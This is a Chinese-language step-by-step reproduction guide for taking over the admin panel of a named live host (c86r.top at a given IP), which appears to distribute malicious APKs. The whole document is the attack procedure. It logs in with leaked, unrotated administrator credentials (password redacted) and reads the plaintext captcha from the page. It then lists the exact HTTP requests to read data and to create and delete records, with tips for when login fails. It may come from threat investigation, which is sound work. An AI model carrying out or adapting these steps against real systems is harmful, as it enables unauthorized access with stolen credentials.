前置条件：
- 能直连 186.240.205.107:443（建议 curl --resolve c86r.top:443:186.240.205.107 直连，避免 DNS 迁移干扰）
- 持有案例已泄露的管理员凭据 pwn1103/<REDACTED>（来源 CASE-rg793，迁移后未轮换）

复现流程：
1. GET /admin/login.php（Host: c86r.top）
   判据：HTTP 200 / ~2606B；Set-Cookie: S945F74ID=<SID>；页面含 csrf 隐藏域（__CSRF__）与 captchaBtn 明文 4 位数字验证码，可直接读取。
   注意：此前一次 404 结论为误报，登录页实际存活。

2. POST /admin/login.php
   Cookie: S945F74ID=<SID>
   body: csrf=<csrf>&username=pwn1103&password=<REDACTED>&captcha=<明文验证码>
   判据：HTTP 302，Location: /admin/index.php?page=overview，即取得 uid=1 管理员会话。

3. 读验证（管理员会话 Cookie 保持）：
   - GET /admin/api/sites.php?action=list → 200 {"code":0,...,"list":[...]}
   - GET /admin/api/apks.php?action=list → 200（约 8716B，含 zs139_b9ad60_rn85y1.apk、evil_2ml36p.apk 等多条记录）
   - GET /admin/api/apk_options.php → 200

4. 写验证（记录级 create+delete）：
   POST /admin/api/sites.php?action=create
   body: csrf=<csrf>&domain=<目标域名>&serial=099&continent=asia&title=first platform&template=index.html&apk_id=492&status=1
   判据：{"code":0,"msg":"已创建","data":{"id":N}}；随后 list 回显该记录 user_id=1。
   POST /admin/api/sites.php?action=delete&id=N → {"code":0,"msg":"已删除"}，list 复原为空。

失败时的常见原因：
- 未带首次 GET 获取的 S945F74ID cookie → csrf/验证码校验失败
- captcha 填错或复用过期验证码 → 登录拒绝（验证码每次刷新，明文直接读）
- csrf 缺失或跨会话复用 → POST 被拒
- 走了 CDN/错误 IP（未 --resolve 直连）→ 打到旧机或 404
- 前台无变化不代表写失败：面板 sites 列表与 vhost 前台解耦，写入记录仅落在面板数据库，不驱动静态前台。